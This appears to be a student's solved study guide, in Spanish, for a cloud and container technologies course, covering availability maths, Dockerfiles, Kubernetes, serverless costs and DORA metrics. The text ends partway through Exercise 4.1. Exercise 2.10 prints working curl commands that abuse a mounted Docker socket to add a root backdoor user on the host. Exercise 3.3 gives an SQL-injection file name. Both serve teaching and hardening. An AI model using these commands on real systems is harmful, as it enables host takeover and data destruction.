# Guía de Estudio y Ejercicios Resuelta — Tecnologías Computacionales I (LINC49)

* **Institución:** Universidad Autónoma del Estado de México (UAEMéx) — Facultad de Ingeniería
* **Licenciatura:** Ingeniería en Computación (Octavo Periodo, 2026B)
* **Asignatura:** Tecnologías Computacionales I (`LINC49`)
* **Profesor:** Dr. J. Servín
* **Alumno:** Zuriel Alexander Sánchez Hinojosa
* **Número de Cuenta:** `1913151`
* **Referencia base:** *Deployment with Docker* (S. Grubor, Packt Publishing, 2017)

---

## Índice de Unidades (30 Ejercicios)

1. [Unidad 1. Cómputo en la Nube](#1-cómputo-en-la-nube) (Ejercicios 1.1 – 1.4)
2. [Unidad 2. Contenedores y Orquestadores](#2-contenedores-y-orquestadores) (Ejercicios 2.1 – 2.10)
3. [Unidad 3. Modelo de Cómputo sin Servidor (Serverless)](#3-modelo-de-cómputo-sin-servidor-serverless) (Ejercicios 3.1 – 3.4)
4. [Unidad 4. Agilidad y DevOps](#4-agilidad-y-devops) (Ejercicios 4.1 – 4.5)
5. [Unidad 5. Desarrollo para Móviles](#5-desarrollo-para-móviles) (Ejercicios 5.1 – 5.5)
6. [Unidad 6. Problemas Integradores](#6-problemas-integradores) (Ejercicios 6.1 – 6.2)

---

## 1. Cómputo en la Nube

### Ejercicio 1.1. Clasificación de servicios

* **(a) IaaS / Nube pública:** El proveedor renta la infraestructura base (máquinas virtuales) a clientes externos; la universidad administra desde el sistema operativo hasta su aplicación de control escolar.
* **(b) IaaS / Nube privada:** El clúster de OpenStack provee aprovisionamiento de cómputo, red y almacenamiento como servicio, pero opera exclusivamente dentro del centro de datos del hospital para sus áreas internas.
* **(c) SaaS (o PaaS si cada alcaldía personaliza módulos) / Nube comunitaria:** Varias organizaciones públicas con misiones y normativas comunes comparten una misma plataforma gubernamental administrada por el estado.
* **(d) FaaS (Serverless / PaaS) / Nube pública:** El desarrollador solo entrega la función en Python y la plataforma gestiona el entorno de ejecución efímero disparado por eventos de almacenamiento.
* **(e) SaaS / Nube pública:** El usuario final consume aplicaciones completas (correo y ofimática web) bajo suscripción sin gestionar servidores, sistema operativo ni código.
* **(f) IaaS o PaaS / Nube híbrida:** Integra infraestructura privada local (donde reside la base de datos) con capacidad elástica en una nube pública para absorber picos estacionales (*cloud bursting*).

### Ejercicio 1.2. Disponibilidad compuesta

* **(a) Tres componentes en serie** ($A_{\text{proxy}} = 0.999$, $A_{\text{api}} = 0.995$, $A_{\text{bd}} = 0.9995$):

$$
A_{\text{total}} = 0.999 \times 0.995 \times 0.9995 = 0.9935079975 \approx \mathbf{0.9935080} \quad (\mathbf{99.3508\%})
$$

Tiempo de caída mensual esperado ($30\text{ días} = 43{,}200\text{ min}$):

$$
(1 - 0.9935079975) \times 43{,}200 = \mathbf{280.45\text{ minutos/mes}} \quad (\approx 4.67\text{ horas})
$$

* **(b) Dos réplicas independientes de la API en paralelo:**

$$
A_{\text{api},2} = 1 - (1 - 0.995)^2 = 1 - 0.000025 = 0.999975 \quad (99.9975\%)
$$

Nueva disponibilidad total del sistema:

$$
A_{\text{total}} = 0.999 \times 0.999975 \times 0.9995 = 0.9984755125 \approx \mathbf{0.9984755} \quad (\mathbf{99.8476\%})
$$

Tiempo de caída mensual esperado:

$$
(1 - 0.9984755125) \times 43{,}200 = \mathbf{65.86\text{ minutos/mes}} \quad (\approx 1.10\text{ horas})
$$

* **(c) Análisis de cuello de botella y estado:**
  El cuello de botella ahora es el proxy Nginx ($99.9\%$). Se mejora colocando dos instancias de Nginx en esquema activo-pasivo o activo-activo con IP virtual flotante (`Keepalived` / VRRP) o detrás de un balanceador de carga administrado. Duplicar la base de datos no equivale al cálculo paralelo simple de la API porque la API es sin estado (*stateless*), mientras que la base de datos guarda estado y requiere sincronización, replicación, quórum para evitar *split-brain* y tiempos de *failover* (Grubor, Cap. 3).

### Ejercicio 1.3. Volumen de datos IoT y cómputo en el borde

* **(a) Envío directo sin gateway** *(convención decimal SI: $1\text{ GB} = 10^9\text{ B}$, $1\text{ TB} = 10^{12}\text{ B}$)*:
  * Tamaño por lectura con sobrecarga del $30\%$: $200\text{ bytes} \times 1.30 = 260\text{ bytes}$ cada $10\text{ s}$ ($6\text{ envíos/min} = 8{,}640\text{ envíos/día}$ por sensor).
  * Tasa total: $\frac{5{,}000 \times 260\text{ bytes}}{10\text{ s}} = 130{,}000\text{ B/s}$.
  * Ancho de banda promedio: $\frac{130{,}000 \times 8\text{ bits}}{10^6} = \mathbf{1.04\text{ Mbps}}$.
  * Volumen diario: $130{,}000\text{ B/s} \times 86{,}400\text{ s} = 11{,}232{,}000{,}000\text{ B} = \mathbf{11.232\text{ GB/día}}$ ($\approx 10.46\text{ GiB/día}$ en unidades binarias).
  * Volumen anual: $11.232\text{ GB/día} \times 365 = 4{,}099.68\text{ GB} \approx \mathbf{4.10\text{ TB/año}}$ ($\approx 3.73\text{ TiB/año}$).

* **(b) Con el gateway de borde** ($120\text{ bytes} \times 1.30 = 156\text{ bytes}$ cada minuto por sensor, $1{,}440\text{ envíos/día}$):
  * Volumen diario: $5{,}000 \times 156\text{ B} \times 1{,}440 = 1{,}123{,}200{,}000\text{ B} = \mathbf{1.1232\text{ GB/día}}$.
  * Factor de reducción: $\frac{11.232\text{ GB}}{1.1232\text{ GB}} = \mathbf{10\times}$ (reducción del **$90\%$** del tráfico hacia la nube).

* **(c) Riesgos y limitaciones:**
  1. El *gateway* se convierte en un punto único de falla (SPOF) local si se daña o pierde energía.
  2. Pérdida de resolución temporal intraminuto al agregar datos.
  No sería aceptable en sistemas industriales de seguridad crítica donde se requiera detectar micro-transitorios en milisegundos o auditar cada muestra cruda.

### Ejercicio 1.4. Responsabilidad compartida ante un incidente

* **Incidente (i) Falla de disco físico:** Responsabilidad del **proveedor de nube**, quien administra el hardware físico y el almacenamiento subyacente en IaaS.
* **Incidente (ii) OpenSSL sin parchear en la VM:** Responsabilidad del **cliente**, pues en IaaS el usuario administra el sistema operativo invitado y sus parches de seguridad.
* **Incidente (iii) Bucket de respaldos público:** Responsabilidad del **cliente**, ya que la configuración de permisos y políticas de acceso sobre los datos siempre recae en el usuario.
* **Cambio al migrar a FaaS o SaaS:** En FaaS y SaaS el incidente **(ii)** pasa a ser responsabilidad del **proveedor**, porque este administra el sistema operativo y las librerías del entorno de ejecución. En cambio, el incidente **(iii)** sigue siendo responsabilidad del **cliente** en cualquier modelo porque ningún proveedor decide qué datos deben ser públicos o privados.

---

## 2. Contenedores y Orquestadores

### Ejercicio 2.1. Diagnóstico de un `Dockerfile`

* **(a) Invalidación de caché de capas:**
  Al modificar `app/main.py` se invalida la caché desde la línea 3 (`COPY . .`) y se reconstruyen todas las capas siguientes (4, 5, 6 y 7), tardando $90\text{ s}$ (`apt-get`) + $120\text{ s}$ (`pip install`) = **$210\text{ segundos}$ ($3.5\text{ min}$)**. Reordenando para dejar las dependencias antes del código fuente, cambiar `app/main.py` reutiliza la caché y tarda menos de $5\text{ s}$ (Grubor, Cap. 2 y 3):

```dockerfile
FROM python:3.12-slim
WORKDIR /code
RUN apt-get update && apt-get install -y --no-install-recommends gcc libpq-dev \
    && rm -rf /var/lib/apt/lists/*
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY . .
CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000"]
```

* **(b) Capas inmutables de `overlay2`:**
  En Docker cada instrucción `RUN` crea una capa de solo lectura inmutable (`overlay2`). Ejecutar `rm -rf /var/lib/apt/lists/*` en la línea 6 solo crea archivos *whiteout* en una capa nueva que ocultan los índices, pero los archivos siguen ocupando espacio físico en la capa de la línea 4 (Grubor, Cap. 2 y 5). Se corrige encadenando el `apt-get` y el `rm -rf` con `&&` dentro del mismo `RUN`.

* **(c) Manejo de señales (`SIGTERM`) y PID 1:**
  La forma *shell* de `CMD` ejecuta `/bin/sh -c` como proceso PID 1. El shell no reenvía la señal `SIGTERM` de `docker stop` al proceso hijo `uvicorn`, por lo que Docker espera los $10\text{ s}$ de gracia antes de forzar el cierre con `SIGKILL` (Grubor, Cap. 1). Se corrige usando la forma *exec* JSON:

```dockerfile
CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000"]
```

* **(d) `Dockerfile` multietapa (*multi-stage*) y `.dockerignore` mínimo:**

```dockerfile
# Dockerfile multi-stage
FROM python:3.12-slim AS builder
WORKDIR /build
RUN apt-get update && apt-get install -y --no-install-recommends gcc libpq-dev \
    && rm -rf /var/lib/apt/lists/*
COPY requirements.txt .
RUN pip install --prefix=/install --no-cache-dir -r requirements.txt

FROM python:3.12-slim
WORKDIR /code
RUN apt-get update && apt-get install -y --no-install-recommends libpq5 \
    && rm -rf /var/lib/apt/lists/*
COPY --from=builder /install /usr/local
COPY . .
CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000"]
```

```dockerignore
# Archivo .dockerignore mínimo
.git
__pycache__/
*.pyc
.venv/
.env
```

![Evidencia Ejercicio 2.1 — Construcción optimizada y pruebas de imagen Docker](docs/img/guia/ej2_1_dockerfile.jpg)

### Ejercicio 2.2. Reparto de CPU con `cgroups`

* **(a) Procesos multihilo en contención ($2\text{ núcleos}$, suma de pesos $= 1024 + 2048 + 512 = 3584$):**
  * **Contenedor A:** $\frac{1024}{3584} \times 2 = \frac{4}{7} \approx \mathbf{0.571\text{ núcleos}}$ ($28.57\%$ del total).
  * **Contenedor B:** $\frac{2048}{3584} \times 2 = \frac{8}{7} \approx \mathbf{1.143\text{ núcleos}}$ ($57.14\%$ del total).
  * **Contenedor C:** $\frac{512}{3584} \times 2 = \frac{2}{7} \approx \mathbf{0.286\text{ núcleos}}$ ($14.29\%$ del total).

* **(b) Procesos de un solo hilo (límite físico de $1.0\text{ núcleo}$ por contenedor):**
  Ninguno puede superar $1.0\text{ núcleo}$ físico. B topa en $1.0\text{ núcleo}$ y el núcleo restante ($1.0$) se reparte entre A y C en proporción $1024 : 512$ ($2 : 1$, suma $1536$):
  * **Contenedor B:** $\mathbf{1.000\text{ núcleo}}$.
  * **Contenedor A:** $\frac{1024}{1536} \times 1.0 = \frac{2}{3} \approx \mathbf{0.667\text{ núcleos}}$.
  * **Contenedor C:** $\frac{512}{1536} \times 1.0 = \frac{1}{3} \approx \mathbf{0.333\text{ núcleos}}$.

* **(c) Peso suave frente a cuota dura:**
  Si B y C están ociosos, A puede usar hasta los $2.0\text{ núcleos}$ completos (si es multihilo) porque `--cpu-shares` es un peso suave que solo actúa cuando hay contención de CPU. En cambio, `--cpus 0.5` es un límite duro del planificador CFS que impide a A pasar de $0.5\text{ núcleos}$ aunque el anfitrión esté libre (Grubor, Cap. 7).

* **(d) Equivalencia en cuota CFS** (periodo estándar de $100{,}000\ \mu\text{s} = 100\text{ ms}$):

```bash
--cpu-period=100000 --cpu-quota=150000
```

![Evidencia Ejercicio 2.2 — Pruebas de reparto de CPU con cgroups](docs/img/guia/ej2_2_cgroups.png)

### Ejercicio 2.3. Planificación de memoria y *bin packing*

* **(a) Límite de memoria y OOM Killer:**
  Consumo en estado estable: $60\text{ MB (maestro)} + 4 \times 150\text{ MB (workers)} = 660\text{ MB}$. Con $25\%$ de margen: $660 \times 1.25 = \mathbf{825\text{ MB}}$ (`--memory 825m`). Si el contenedor rebasa este límite duro, el *OOM Killer* del kernel de Linux mata el proceso con señal `SIGKILL` y el contenedor termina con **código de salida `137`** (Grubor, Cap. 7).

* **(b) Capacidad por nodo y tolerancia a fallas ($4\text{ GB} - 0.5\text{ GB} = 3.5\text{ GB}$ útiles):**
  * Tanto en decimal ($3{,}500\text{ MB}$) como en binario ($3{,}584\text{ MB}$): $\lfloor 3584 / 825 \rfloor = \mathbf{4\text{ réplicas por nodo}}$.
  * Para $14\text{ réplicas}$ en operación normal bastan $\lceil 14 / 4 \rceil = \mathbf{4\text{ nodos}}$ (capacidad de $16\text{ réplicas}$). Para sobrevivir la caída de $1\text{ nodo}$ manteniendo las $14$ réplicas activas, se necesitan **$5\text{ nodos}$** (al caer uno quedan $4\text{ nodos activos} \times 4 = 16 \ge 14$).

* **(c) Efecto cascada al subir el límite a $1\text{ GB}$ ($1{,}024\text{ MB}$):**
  En cada nodo de $3.5\text{ GB}$ útiles solo caben $\lfloor 3.5 / 1.0 \rfloor = \mathbf{3\text{ réplicas}}$ ($25\%$ menos densidad y $0.5\text{ GB}$ desperdiciados por nodo). Para $14\text{ réplicas}$ ahora se requieren $\lceil 14 / 3 \rceil = \mathbf{5\text{ nodos normales}}$ y **$6\text{ nodos}$** para tolerar la caída de un nodo. Un pequeño aumento en el límite de RAM provoca un efecto cascada en el *bin packing* que encarece toda la infraestructura (Grubor, Cap. 7).

### Ejercicio 2.4. Volúmenes y permisos `UID`/`GID`

* **(a) Causa de `Permission denied`:**
  El kernel de Linux evalúa permisos por `UID` y `GID` numéricos en los inodos, no por nombre de usuario (Grubor, Cap. 5). El directorio del anfitrión pertenece a `UID 0` (`root`) con modo `755` (`rwxr-xr-x`), lo que solo permite escribir al `UID 0`. Como el contenedor corre como `UID 1000` (`app`), el kernel rechaza la escritura con `Permission denied`.

* **(b) Correcciones válidas y riesgo de `chmod 777`:**
  1. Cambiar el propietario en el anfitrión con `chown -R 1000:1000 /srv/uploads`.
  2. Usar un script de entrada (*wrapper*) que ajuste permisos al arrancar y luego cambie al usuario limitado (Grubor, Cap. 5).
  Hacer `chmod 777` es una mala práctica porque permite que cualquier usuario o proceso comprometido en el anfitrión modifique o inyecte archivos en el directorio compartido.

* **(c) Volumen nombrado vacío frente a *bind mount*:**
  Cuando se monta un volumen nombrado vacío sobre un directorio que ya existe en la imagen (`/data/uploads`), Docker copia automáticamente el contenido, propietario (`UID 1000`) y permisos de esa ruta de la imagen hacia el nuevo volumen, a diferencia de un montaje *bind* donde el directorio del anfitrión eclipsa los metadatos de la imagen (Grubor, Cap. 5).

![Evidencia Ejercicio 2.4 — Verificación de volúmenes y permisos UID/GID](docs/img/guia/ej2_4_volumenes_uid.png)

### Ejercicio 2.5. Depuración de un `Deployment` y `Service` en Kubernetes

1. **Selector del `Service` incorrecto:** El `Service` busca `selector: { app: api }`, pero los Pods tienen la etiqueta `app: api-web`. *Consecuencia:* La lista de `Endpoints` queda vacía y `curl http://api/` no conecta. *Corrección:* Cambiar el selector del `Service` a `app: api-web`.
2. **`targetPort` incorrecto en el `Service`:** El `Service` envía el tráfico a `targetPort: 80`, mientras que el contenedor escucha en `containerPort: 8000`. *Consecuencia:* Conexión rechazada. *Corrección:* Cambiar a `targetPort: 8000`.
3. **Uso de etiqueta mutable `:latest`:** La imagen `registro.mx/api:latest` impide despliegues reproducibles y *rollbacks* confiables. *Corrección:* Fijar una versión inmutable o *digest* (ej. `registro.mx/api:1.2.0`).
4. **Falta de `readinessProbe`:** Sin sonda de disponibilidad (*readiness*), Kubernetes envía tráfico a los Pods nuevos apenas se crea el contenedor, antes de que la aplicación termine de arrancar, generando errores `502` durante los despliegues. *Corrección:* Agregar un `readinessProbe` en el puerto `8000`.
5. **`livenessProbe` acoplada a la base de datos (`/salud-bd`):** Si la base de datos sufre una lentitud temporal, todos los Pods fallan su sonda de `liveness` a la vez y Kubernetes los mata y reinicia simultáneamente. Esa tormenta de reinicios y reconexiones tumba por completo el servicio y satura aún más la base de datos (falla en cascada). *Corrección:* La sonda `livenessProbe` solo debe verificar la salud local del proceso (ej. `/healthz`), dejando la validación de dependencias para `readinessProbe`.

![Evidencia Ejercicio 2.5 — Depuración de manifiestos en Kubernetes](docs/img/guia/ej2_5_kubernetes.png)

### Ejercicio 2.6. Aritmética de actualizaciones progresivas

* **(a) Con $r = 10$ réplicas:**
  * $\text{maxSurge} = \lceil 10 \times 0.25 \rceil = \lceil 2.5 \rceil = 3 \implies$ Máximo de Pods simultáneos: $10 + 3 = \mathbf{13\text{ Pods}}$.
  * $\text{maxUnavailable} = \lfloor 10 \times 0.25 \rfloor = \lfloor 2.5 \rfloor = 2 \implies$ Mínimo de Pods disponibles: $10 - 2 = \mathbf{8\text{ Pods}}$.

* **(b) Duración en Docker Swarm** ($12\text{ réplicas}$, `--update-parallelism 3`, $20\text{ s}$/lote, `--update-delay 15s`):
  Se ejecutan $12 / 3 = 4$ lotes con $3$ esperas entre ellos:

$$
\text{Duración total} = (4 \times 20\text{ s}) + (3 \times 15\text{ s}) = 80\text{ s} + 45\text{ s} = \mathbf{125\text{ segundos}} \quad (2\text{ min } 5\text{ s})
$$

* **(c) Coexistencia de versiones incompatibles y estrategia *blue-turquoise-green*:**
  Durante los $125\text{ s}$ de actualización coexisten réplicas viejas y nuevas atendiendo peticiones; si cambia el nombre de un campo JSON, los clientes recibirán respuestas incompatibles según la réplica que les toque. Un despliegue *blue-turquoise-green* (Grubor, Cap. 7) lo resuelve introduciendo una versión intermedia (*turquoise*) que expone tanto el campo antiguo como el nuevo hasta actualizar a todos los clientes, antes de pasar a la versión final (*green*).

### Ejercicio 2.7. Quórum y zonas de disponibilidad

* **(a) Tabla de tolerancia a fallas en Raft** ($\text{Mayoría} = \lfloor n/2 \rfloor + 1$; $\text{Fallas toleradas} = \lfloor (n-1)/2 \rfloor$):

| Nodos administradores ($n$) | Mayoría requerida (Quórum) | Fallas máximas toleradas |
| :---: | :---: | :---: |
| 1 | 1 | 0 |
| 2 | 2 | 0 |
| 3 | 2 | 1 |
| 4 | 3 | 1 |
| 5 | 3 | 2 |
| 6 | 4 | 2 |
| 7 | 4 | 3 |

* **¿Por qué $4$ no es mejor que $3$?** Un clúster de $4$ administradores tolera exactamente la misma cantidad de fallas que uno de $3$ (solo $1$ falla), pero exige confirmar cada escritura en $3$ nodos en lugar de $2$, aumentando la latencia de red y el riesgo de perder quórum (Grubor, Cap. 9).

* **(b) Distribución en 2 zonas frente a 3 zonas (5 administradores):**
  Con $5$ administradores en $2$ zonas ($3 + 2$), si cae la zona que aloja $3$ nodos solo quedan $2$ vivos y se pierde el quórum (se requieren $3$). En cambio, repartidos en $3$ zonas ($2 + 2 + 1$), si cae cualquiera de las zonas quedan al menos $3$ nodos activos ($2 + 1$ o $2 + 2$) y el clúster conserva el quórum.

* **(c) Pérdida de quórum en Swarm:**
  El **plano de control** se congela: no se pueden crear, actualizar ni escalar servicios, ni reprogramar contenedores caídos. Sin embargo, el **plano de datos** sigue funcionando: los contenedores que ya estaban corriendo continúan atendiendo peticiones (Grubor, Cap. 9).

### Ejercicio 2.8. Agotamiento de puertos efímeros

* **(a) Rango estándar (`32768–60999`) con `TIME_WAIT` de $60\text{ s}$:**
  * Puertos disponibles: $60999 - 32768 + 1 = \mathbf{28{,}232\text{ puertos efímeros}}$.
  * Tasa máxima: $\frac{28{,}232}{60\text{ s}} = \mathbf{470.53\text{ conexiones/segundo}}$.

* **(b) Carga de $600\text{ peticiones/s}$ y ajuste del rango (`25000–65000`):**
  A $600\text{ peticiones/s}$ se supera el límite de $470.53\text{ conex/s}$ y se agotan las tuplas TCP (`EADDRNOTAVAIL`). Ampliando el rango a `25000–65000` (Grubor, Cap. 7): $65000 - 25000 + 1 = \mathbf{40{,}001\text{ puertos}}$, lo que permite $\frac{40{,}001}{60\text{ s}} = \mathbf{666.68\text{ conexiones/s}}$ (sí es suficiente para $600\text{ req/s}$). *Precaución:* Verificar que ningún servicio local escuche en puertos fijos $\ge 25000$ para evitar colisiones de puertos.

* **(c) Solución de fondo:**
  Implementar un *pool* de conexiones persistentes (*connection pooling* / `Keep-Alive`) hacia la base de datos. Es mucho mejor que ajustar el kernel porque reutiliza un número reducido de sockets abiertos, eliminando la sobrecarga del *handshake* TCP y los cierres en `TIME_WAIT` por cada consulta.

### Ejercicio 2.9. Descubrimiento de servicios

| Criterio | Descubrimiento del lado del cliente | Descubrimiento del lado del servidor |
| :--- | :--- | :--- |
| **Dónde vive la lógica de balanceo** | En el propio cliente (librería o SDK inteligente). | En un balanceador, proxy o router intermedio. |
| **Número de saltos de red** | 1 salto directo ($\text{Cliente} \to \text{Instancia}$). | 2 saltos ($\text{Cliente} \to \text{Balanceador/VIP} \to \text{Instancia}$). |
| **Acoplamiento con el registro** | Alto: el cliente debe consultar directamente al registro de servicios. | Bajo/Nulo: el cliente solo invoca un nombre DNS o IP virtual fija. |
| **Comportamiento si muere una instancia entre consultas** | El cliente puede intentar conectarse a la IP caída en caché y debe manejar el reintento. | El proxy/balanceador filtra los *backends* caídos o sufre caché DNS si el TTL no ha expirado. |

* **Clasificación:** Un `Service ClusterIP` de Kubernetes corresponde al patrón **del lado del servidor** (el cliente habla con una IP virtual y `kube-proxy`/`iptables` balancea el tráfico). El DNS interno de Docker Compose con varias réplicas (*DNS round-robin*) actúa en la práctica como descubrimiento **del lado del cliente** (el DNS devuelve las IPs de los contenedores y el cliente elige y se conecta directamente sin un proxy intermedio).

### Ejercicio 2.10. Endurecimiento de contenedores

* **Por qué montar `/var/run/docker.sock` equivale a acceso `root`:**
  El demonio de Docker corre con privilegios de `root` en el anfitrión y escucha peticiones HTTP sobre el socket Unix `/var/run/docker.sock`. Cualquier contenedor con acceso a ese socket puede ordenarle al demonio crear un nuevo contenedor que monte la raíz `/` del anfitrión con permisos de lectura/escritura y tomar control total del servidor (Grubor, Cap. 6).

* **Ataque concreto en dos comandos desde el contenedor** (Grubor, Cap. 6):

```bash
# 1. Solicitar al socket crear un contenedor que monte / del anfitrión en /mnt:
curl -s --unix-socket /var/run/docker.sock -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu","Cmd":["sh","-c","chroot /mnt useradd -o -u 0 backdoor"],"Mounts":[{"Type":"bind","Source":"/","Target":"/mnt","RW":true}]}' \
  -X POST http://localhost/v1.29/containers/create

# 2. Iniciar el contenedor creado usando el ID devuelto:
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/v1.29/containers/<ID_DEVUELTO>/start
```

* **Ejecución endurecida con mínimo privilegio:**

```bash
docker run -d \
  --cap-drop ALL \
  --cap-add NET_BIND_SERVICE \
  --security-opt no-new-privileges \
  --read-only \
  --tmpfs /run --tmpfs /tmp \
  -p 80:80 \
  -v /var/run/docker.sock:/var/run/docker.sock:ro \
  dashboard:1.0
```

> **Nota técnica de seguridad (auditoría):** Montar `/var/run/docker.sock` con `:ro` evita modificar o borrar el archivo del socket en el sistema de archivos, pero **no impide enviar peticiones `POST` al socket Unix** (por lo que en Linux sigue permitiendo crear contenedores si el demonio acepta escritura en el socket). La mitigación definitiva en producción es no exponer `/var/run/docker.sock` al contenedor de aplicación, o interponer un *proxy* filtrador de API como `tecnativa/docker-socket-proxy` habilitando únicamente `GET` de lectura.

![Evidencia Ejercicio 2.10 — Endurecimiento de contenedor y pruebas de capacidades](docs/img/guia/ej2_10_hardening.png)

---

## 3. Modelo de Cómputo sin Servidor (Serverless)

### Ejercicio 3.1. Punto de equilibrio: FaaS frente a una máquina virtual

* **(a) Configuración base** ($m = 0.5\text{ GB} = 512\text{ MB}$, $t = 0.2\text{ s} = 200\text{ ms}$, consumo $= 0.5 \times 0.2 = 0.1\text{ GB}\cdot\text{s}$ por invocación; tarifa de cómputo estándar $= \frac{0.00005}{3} = \frac{1}{60{,}000} \approx 0.0000166667\text{ USD/(GB}\cdot\text{s)}$):
  * Costo por invocación: $\frac{0.20}{10^6} + \left(0.1 \times \frac{1}{60{,}000}\right) = 0.0000002 + 0.00000166667 = \mathbf{0.00000186667\text{ USD}}$.
  * Punto de equilibrio frente a la VM de $70\text{ USD/mes}$:

$$
N = \frac{70}{0.0000018666\overline{6}} = \mathbf{37{,}500{,}000\text{ invocaciones/mes}}
$$

  *(Nota: usando la constante truncada a 10 decimales `0.0000166667`, $N = 37{,}499{,}933$ invocaciones).*
  * En peticiones por segundo promedio ($30\text{ días} = 2{,}592{,}000\text{ s}$): $\frac{37{,}500{,}000}{2{,}592{,}000} = \mathbf{14.47\text{ peticiones/s}}$.

* **(b) Con $m = 1.0\text{ GB}$ y $t = 0.11\text{ s}$** ($\text{consumo} = 0.11\text{ GB}\cdot\text{s}$ por invocación):
  * Nuevo costo por invocación: $0.0000002 + \left(0.11 \times \frac{1}{60{,}000}\right) = \mathbf{0.0000020333\overline{3}\text{ USD}}$.
  * Nuevo punto de equilibrio:

$$
N = \frac{70}{0.0000020333\overline{3}} = \mathbf{34{,}426{,}230\text{ invocaciones/mes}} \quad (\mathbf{13.28\text{ req/s}})
$$

  *(O $34{,}426{,}167$ invocaciones con `0.0000166667`).* Sí cambia (baja **$\approx 8.20\%$**), pero aun así convendría subir la memoria si reducir la latencia casi a la mitad (de $200\text{ ms}$ a $110\text{ ms}$) es prioritario para el SLA del usuario.

* **(c) Costos ocultos:**
  * *Dos costos ignorados que favorecen a FaaS:* (1) Tiempo de ingeniería en administración, parches de SO y configuración de autoescalado; (2) costo de pagar capacidad ociosa en la VM para soportar picos de tráfico y redundancia multizona.
  * *Un costo ignorado que favorece a la VM:* El cobro adicional de servicios acoplados en FaaS como API Gateway (que suele costar más por millón de llamadas que la propia función) y transferencia/egreso de datos.

### Ejercicio 3.2. Concurrencia y arranque en frío

* **(a) Ley de Little ($L = \lambda \times W$):**

$$
L = 300\text{ req/s} \times 0.25\text{ s} = \mathbf{75\text{ ejecuciones concurrentes necesarias}}
$$

Con el límite actual de $50$ ejecuciones concurrentes, el proveedor aplicará *throttling* (errores `HTTP 429 Too Many Requests`) a un tercio del tráfico ($25/75 = 33.3\%$). El rendimiento máximo sostenible con límite de $50$ es:

$$
\lambda_{\max} = \frac{50}{0.25\text{ s}} = \mathbf{200\text{ peticiones/s}}
$$

* **(b) Latencia promedio frente a percentil $99$ ($p99$):**
  Latencia en caliente $= 80\text{ ms}$; latencia con arranque en frío $= 80 + 900 = 980\text{ ms}$.
  * Latencia promedio: $(0.98 \times 80\text{ ms}) + (0.02 \times 980\text{ ms}) = 78.4 + 19.6 = \mathbf{98\text{ ms}}$.
  * Percentil $99$ ($p99$): Como el $2\%$ más lento sufre arranque en frío (del percentil $98$ al $100$), el **$p99 \approx 980\text{ ms}$**.
  * El promedio engaña porque aparenta un servicio rápido ($< 100\text{ ms}$), ocultando que $1$ de cada $50$ peticiones tarda casi $1\text{ segundo}$.

* **(c) Estrategias de mitigación:**
  1. *Concurrencia aprovisionada (Provisioned Concurrency):* Mantiene instancias precalentadas listas, pero elimina el escalamiento a cero y genera cobro fijo continuo.
  2. *Reducir el tamaño del paquete y usar runtimes compilados ligeros (Go/Rust):* Disminuye el tiempo de inicialización, pero limita librerías pesadas o exige migrar código.

### Ejercicio 3.3. Diseño orientado a eventos e idempotencia

* **(a) Ciclo recursivo infinito:**
  Guardar la miniatura `mini-` en el mismo bucket `fotos` dispara un nuevo evento `ObjectCreated`, el cual vuelve a invocar la función para hacer la miniatura de la miniatura (`mini-mini-...`), creando un ciclo infinito recursivo de ejecuciones que multiplica exponencialmente la factura en la nube. Se corrige guardando las miniaturas en un bucket separado (ej. `fotos-miniaturas`).

* **(b) Entrega *al menos una vez* e idempotencia:**
  Un mismo evento puede procesarse dos o más veces, duplicando filas en la tabla de metadatos y reprocesando la imagen. Se hace idempotente utilizando el identificador único del objeto o su hash (`object_key + eTag`) como clave primaria/única y realizando una operación condicional o `UPSERT` (`INSERT ... ON CONFLICT DO NOTHING`).

* **(c) Política IAM reescrita aplicando mínimo privilegio** (lectura en el bucket de entrada y escritura en el bucket de salida):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject"],
      "Resource": "arn:aws:s3:::fotos/*"
    },
    {
      "Effect": "Allow",
      "Action": ["s3:PutObject"],
      "Resource": "arn:aws:s3:::fotos-miniaturas/*"
    }
  ]
}
```

* **(d) Prevención de inyección SQL en eventos:**
  Un atacante puede subir un archivo cuyo nombre sea `foto'); DROP TABLE metadatos;--`. Al interpolar el nombre directamente con un *f-string*, se ejecuta una inyección SQL a través del evento. Se corrige utilizando consultas parametrizadas (*prepared statements*):

```python
cursor.execute("INSERT INTO fotos (nombre) VALUES (%s)", (evento['nombre'],))
```

### Ejercicio 3.4. ¿Sin servidor o contenedores?

* **(a) Webhook de pagos ($200\text{ eventos/día}$):** **FaaS.** Tráfico muy bajo y esporádico, ejecución corta sin estado; el escalamiento a cero hace que el costo sea prácticamente nulo.
* **(b) Servidor de juego multijugador (WebSocket de $40\text{ min}$):** **Contenedores en un orquestador.** Mantiene estado en memoria y conexiones persistentes que superan el tiempo máximo de ejecución de FaaS ($15\text{ min}$ en AWS Lambda).
* **(c) Transcodificación de videos de $2\text{ horas}$:** **Combinación (FaaS + Contenedores/Batch).** Una función FaaS ligera recibe el evento de subida y valida metadatos, pero delega el procesamiento pesado a un *Job* en contenedores (Kubernetes Job / AWS Batch), ya que la duración y consumo de CPU exceden los límites de FaaS.
* **(d) API de catálogo ($800\text{ req/s}$ constantes, $p99 < 50\text{ ms}$):** **Contenedores en un orquestador.** Con carga alta y constante, mantener contenedores activos resulta mucho más económico que pagar millones de invocaciones FaaS, además de evitar picos de latencia por arranques en frío para cumplir el $p99$ de $50\text{ ms}$.

---

## 4. Agilidad y DevOps

### Ejercicio 4.1. Métricas DORA a partir de una bitácora

* **(a) Cálculo de las cuatro métricas DORA ($10$ despliegues en $10$ días hábiles):**
  * **Frecuencia de despliegue:** $\frac{10\text{ despliegues}}{10\text{ días hábiles}} = \mathbf{1\text{ despliegue/día hábil}}$ ($5$ por semana).
  * **Tiempo de entrega de cambios (*Lead Time*):** Ordenando los $10$ tiempos `[1, 2, 3, 3, 4, 5, 6, 8, 26, 30]` h:
    * *Media:* $\frac{88}{10} = \mathbf{8.8\text{ horas}}$.
